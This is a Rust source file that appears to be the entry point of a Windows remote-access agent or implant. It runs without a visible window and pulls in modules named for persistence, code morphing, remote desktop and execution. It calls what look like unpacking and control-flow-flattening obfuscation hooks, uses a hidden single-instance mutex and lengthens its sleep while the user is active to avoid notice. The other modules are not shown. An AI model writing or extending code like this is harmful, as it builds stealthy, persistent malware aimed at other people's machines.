#![windows_subsystem = "windows"]
#![cfg(windows)]

mod cfg;
mod chain;
mod exec;
mod fs;
mod http;
mod morph;
mod persist;
mod pe;
mod rd;
mod smap;
mod sync;
mod util;

use std::sync::atomic::{AtomicUsize, Ordering};

use windows_sys::Win32::Foundation::{GetLastError, ERROR_ALREADY_EXISTS};
use windows_sys::Win32::System::Com::{CoInitializeEx, COINIT_MULTITHREADED};
use windows_sys::Win32::System::LibraryLoader::{GetModuleHandleW, GetProcAddress};
use windows_sys::Win32::System::SystemInformation::GetTickCount;
use windows_sys::Win32::System::Threading::{
    CreateEventW, CreateMutexW, WaitForSingleObject,
};
use windows_sys::Win32::UI::Input::KeyboardAndMouse::{GetLastInputInfo, LASTINPUTINFO};

use crate::cfg::AgentConfig;
use crate::util::wide;

fn wait_handle() -> *mut core::ffi::c_void {
    static EV: AtomicUsize = AtomicUsize::new(0);
    let cur = EV.load(Ordering::Relaxed);
    if cur != 0 {
        return cur as *mut core::ffi::c_void;
    }
    unsafe {
        let h = CreateEventW(std::ptr::null(), 1, 0, std::ptr::null());
        if !h.is_null() {
            EV.store(h as usize, Ordering::Relaxed);
        }
        h
    }
}

pub fn sleep_ms(ms: u32) {
    crate::morph::cff_enter();
    let mut wait = ms.max(40);
    unsafe {
        let mut info = LASTINPUTINFO {
            cbSize: std::mem::size_of::<LASTINPUTINFO>() as u32,
            dwTime: 0,
        };
        if GetLastInputInfo(&mut info) != 0 {
            let idle = GetTickCount().wrapping_sub(info.dwTime);
            if idle < 8000 {
                wait = wait.saturating_mul(2).min(9000);
            }
        }
        let h = wait_handle();
        if h.is_null() {
            windows_sys::Win32::System::Threading::Sleep(wait);
        } else {
            WaitForSingleObject(h, wait);
        }
    }
}

fn only_one() -> bool {
    let name = crate::cfg::hid_mutex();
    if name.is_empty() {
        return true;
    }
    let w = wide(&name);
    unsafe {
        let h = CreateMutexW(std::ptr::null(), 1, w.as_ptr());
        if h.is_null() {
            return true;
        }
        GetLastError() != ERROR_ALREADY_EXISTS
    }
}

fn dpi_aware() {
    unsafe {
        let u32 = GetModuleHandleW(wide("user32.dll").as_ptr());
        if u32.is_null() {
            return;
        }
        if let Some(set_ctx) = GetProcAddress(u32, b"SetProcessDpiAwarenessContext\0".as_ptr()) {
            type Fn = unsafe extern "system" fn(isize) -> i32;
            let f: Fn = std::mem::transmute(set_ctx);
            if f(-4) != 0 {
                return;
            }
        }
        if let Some(set_aware) = GetProcAddress(u32, b"SetProcessDPIAware\0".as_ptr()) {
            type Fn = unsafe extern "system" fn() -> i32;
            let f: Fn = std::mem::transmute(set_aware);
            let _ = f();
        }
    }
}

fn main() {
    crate::morph::oep_unlock();
    if !only_one() {
        return;
    }
    dpi_aware();
    unsafe {
        CoInitializeEx(std::ptr::null(), COINIT_MULTITHREADED as u32);
    }
    let Some(cfg) = AgentConfig::load() else {
        return;
    };
    crate::pe::detach_shell();
    let _ = sync::run(cfg);
}
